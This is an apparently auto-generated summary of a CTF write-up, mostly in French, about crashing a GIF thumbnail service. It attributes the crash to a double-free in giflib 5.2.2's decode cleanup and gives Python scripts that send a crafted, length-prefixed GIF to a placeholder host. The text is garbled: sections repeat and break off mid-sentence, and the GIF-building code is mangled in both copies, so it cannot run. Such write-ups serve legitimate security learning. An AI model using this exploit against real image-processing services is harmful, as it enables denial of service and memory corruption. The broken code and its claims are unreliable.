# VULN#004 · Ghost-Pixel thumbnail service — Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-16D91D814AF3B741`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/vuln-research/vuln004-ghostpixel.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/vuln-research/vuln004-ghostpixel.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Unknown
**Difficulty:** 

## Description

A thumbnail service decodes whatever GIF file you send it.* You are given the exact source tree the target binary is built from.* Ghost-Pixel thumbnail service — {target_ip}:7029 On récupère donc une archive giflib-src.tar.gz qui contient l'arbre complet des sources de giflib 5.2.2 (dernière release en date, post-fix de CVE-2023-48161 et CVE-2022-28506), plus un sous-dossier harness/ avec un harness.c minimal qui est très probablement le binaire embarqué côté serveur. Le harness est volontairement "robuste" dans son pattern d'usage — c'est un détail important qui oriente toute la recherche de vuln. Le commentaire est un gentlemen's agreement : open → slurp → close, même si slurp échoue. C

## Concept

A thumbnail service decodes whatever GIF file you send it.* You are given the exact source tree the target binary is built from.* Ghost-Pixel thumbnail service — {target_ip}:7029 On récupère donc une archive giflib-src.tar.gz qui contient l'arbre complet des sources de giflib 5.2.2 (dernière release en date, post-fix de CVE-2023-48161 et CVE-2022-28506), plus un sous-dossier harness/ avec un harness.c minimal qui est très probablement le binaire embarqué côté serveur. Le harness est volontairement "robuste" dans son pattern d'usage — c'est un détail important qui oriente toute la recherche de vuln. Le commentaire est un gentlemen's agreement : open → slurp → close, même si slurp échoue. C

## Objective

Reproduce the documented solution for VULN#004 · Ghost-Pixel thumbnail service — Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Briefing
- 2. Recon : identifier le protocole wire
- 3. La vulnérabilité
- 4. Construction de l'exploit

## Tools

python, file

## Phases

### analysis: 1. Briefing

A thumbnail service decodes whatever GIF file you send it.* You are given the exact source tree the target binary is built from.* Ghost-Pixel thumbnail service — {target_ip}:7029 On récupère donc une archive giflib-src.tar.gz qui contient l'arbre complet des sources de giflib 5.2.2 (dernière release en date, post-fix de CVE-2023-48161 et CVE-2022-28506), plus un sous-dossier harness/ avec un harness.c minimal qui est très probablement le binaire embarqué côté serveur. Le harness est volontair

```c
/* Minimal harness: open a GIF file, slurp it, then ALWAYS close it
 * regardless of the slurp result -- this is the standard, expected usage
 * pattern for the giflib decode API (open -> slurp -> close), and is what
 * a robust caller (or e.g. a fuzzing harness, or any program that wants
 * to clean up File handles / memory on error) would do.
 */
int main(int argc, char **argv) {
    int Error = 0;
    GifFileType *GifFile = DGifOpenFileName(argv[1], &Error);
    if (!GifFile) return 1;

    int slurpResult = DGifSlurp(GifFile);
    /* ...log... */
    int closeResult = DGifCloseFile(GifFile, &CloseError);  // <-- ALWAYS
    return 0;
}
```

### recon: 2. Recon : identifier le protocole wire

Le service écoute sur TCP/7029. Premier contact : → pas de banner. Le serveur attend qu'on parle le premier. On tente d'envoyer un GIF 1×1 brut (35 octets) : On tente un GIF 100×100 (3804 octets), plusieurs préfixes longueur, HTTP POST, etc. : Protocole wire identifié : Le serveur lit 4 octets, interprète la valeur comme la taille du GIF qui suit, lit exactement N octets, les dépose dans un fichier temporaire, et lance le harness dessus. Si le binaire crashe, il renvoie le flag.

```python
import socket, select, time
s = socket.socket(); s.settimeout(10)
s.connect(('{target_ip}', 7029))
s.setblocking(False)
time.sleep(0.5)
r,_,_ = select.select([s],[],[],0.5)
print(r and s.recv(4096) or "no banner")
```

**Expected:** recv 19B: status: bad length
...
[ 4 octets big-endian = longueur N du GIF ] [ N octets de données GIF ]

### analysis: 3. La vulnérabilité

Le harness commente lui-même le piège : "open -> slurp -> close, regardless of the slurp result"* Quand DGifSlurp réussit, le cleanup dans DGifCloseFile se passe bien. Mais quand DGifSlurp échoue partiellement (alloue déjà la SavedImage, remplis le RasterBits, puis échoue sur la suite), l'appel à DGifCloseFile va libérer une zone déjà libérée par le chemin d'erreur interne de DGifSlurp. C'est le classique double-free in decode cleanup signalé dans la réponse serveur : Le code source 5.2.2 livré

Documented artifact:
status: crash confirmed (double-free in giflib decode cleanup)
FLAG: <REDACTED_FLAG>

### exploitation: 4. Construction de l'exploit

Le GIF envoyé est un GIF89a 100×100 tout à fait valide : Lancement :

```python
import struct

def build_gif(width, height, palette_size=4):
    out  = b'GIF89a'
    bpp  = max(1, (palette_size - 1).bit_length())          # 2 → bpp=2
    packed = 0x80 | ((bpp - 1) > i) & 1)
    push(clear, bpp + 1)
    for _ in range(width * height):
        push(0, bpp + 1)
    push(eof, bpp + 1)

    # Pack bits LSB-first into bytes
    blob = bytearray()
    for i in range(0, len(bits), 8):
        b = 0
        for j in range(8):
            if i + j I', len(gif))         # 4 octets BE = 0x00000EDC
payload = prefix + gif                       # 3808 octets au total
```

### exploitation: 4. Construction de l'exploit (command 2)

Le GIF envoyé est un GIF89a 100×100 tout à fait valide : Lancement :

```python
import socket, select, time

s = socket.socket(); s.settimeout(10)
s.connect(('{target_ip}', 7029))
time.sleep(0.3)
s.sendall(payload)
s.setblocking(False)

chunks, deadline = [], time.time() + 10
while time.time() < deadline:
    r,_,_ = select.select([s],[],[],0.5)
    if r:
        d = s.recv(8192)
        if not d: break
        chunks.append(d)
print(b''.join(chunks).decode())
```

### analysis: 5. Sortie serveur

Reproductible 3 fois de suite, délai < 1 s entre send et réponse. Le serveur signale lui-même la signature du bug : "double-free in giflib decode cleanup".

Documented artifact:
status: crash confirmed (double-free in giflib decode cleanup)
FLAG: <REDACTED_FLAG>

### analysis: 8. Code complet (reproductible)

Sortie attendue : Writeup par Le_Geek — BUG|PWN · Cyber.Industries CTF · VULN#004 Ghost-Pixel.*

```python
#!/usr/bin/env python3
"""VULN#004 Ghost-Pixel exploit — giflib double-free in decode cleanup."""
import struct, socket, select, time

TARGET = ('{target_ip}', 7029)

def build_gif(w, h, palette_size=4):
    out  = b'GIF89a'
    bpp  = max(1, (palette_size - 1).bit_length())
    packed = 0x80 | ((bpp - 1) > i) & 1)
    push(clear, bpp + 1)
    for _ in range(w * h): push(0, bpp + 1)
    push(eof, bpp + 1)
    blob = bytearray()
    for i in range(0, len(bits), 8):
        b = 0
        for j in range(8):
            if i + j I', len(gif)) + gif

s = socket.socket(); s.settimeout(10)
s.connect(TARGET)
time.sleep(0.3)
s.sendall(payload)
s.setblocking(False)

chunks, deadline = [], time.time() + 10
while time.time() < deadline:
    r,_,_ = select.select([s],[],[],0.5)
    if r:
        d = s.recv(8192)
        if not d: break
        chunks.append(d)
print(b''.join(chunks).decode())
s.close()
```

### analysis: 8. Code complet (reproductible) (command 2)

Sortie attendue : Writeup par Le_Geek — BUG|PWN · Cyber.Industries CTF · VULN#004 Ghost-Pixel.*

Documented artifact:
status: crash confirmed (double-free in giflib decode cleanup)
FLAG: <REDACTED_FLAG>

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/vuln-research/vuln004-ghostpixel.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/vuln-research/vuln004-ghostpixel.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
